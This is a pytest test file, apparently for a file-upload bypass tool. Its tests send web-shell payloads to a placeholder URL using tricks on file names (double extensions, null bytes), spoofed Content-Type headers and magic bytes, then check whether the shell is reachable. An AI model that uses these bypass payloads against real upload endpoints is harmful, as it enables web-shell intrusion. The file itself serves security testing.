import pytest
import requests
from src.core.uploader import Uploader
from src.core.detector import Detector
from src.techniques.extension_bypass import ExtensionBypass
from src.techniques.content_type_bypass import ContentTypeBypass
from src.techniques.magic_byte_bypass import MagicByteBypass
from src.techniques.null_byte_bypass import NullByteBypass

class TestFileUploadBypass:

    @pytest.fixture
    def setup(self):
        self.uploader = Uploader()
        self.detector = Detector()
        self.target_url = "http://example.com/upload"  # Replace with actual target URL

    def test_extension_bypass(self, setup):
        payload = "shell.php.jpg"  # Example payload
        response = self.uploader.upload_file(self.target_url, payload)
        assert self.detector.is_upload_successful(response)

    def test_content_type_bypass(self, setup):
        payload = "shell.php"  # Example payload
        headers = {'Content-Type': 'image/jpeg'}
        response = requests.post(self.target_url, files={'file': open(payload, 'rb')}, headers=headers)
        assert self.detector.is_upload_successful(response)

    def test_magic_byte_bypass(self, setup):
        payload = "shell_magic.jpg"  # Example payload with magic bytes
        response = self.uploader.upload_file(self.target_url, payload)
        assert self.detector.is_upload_successful(response)

    def test_null_byte_bypass(self, setup):
        payload = "shell.php%00.jpg"  # Example payload with null byte
        response = self.uploader.upload_file(self.target_url, payload)
        assert self.detector.is_upload_successful(response)

    def test_combined_techniques(self, setup):
        payload = "shell.php.jpg"  # Example payload
        response = self.uploader.upload_file(self.target_url, payload)
        if self.detector.is_upload_successful(response):
            assert "shell.php" in response.text  # Check if the shell is accessible
        else:
            assert "Upload failed" in response.text  # Check for failure message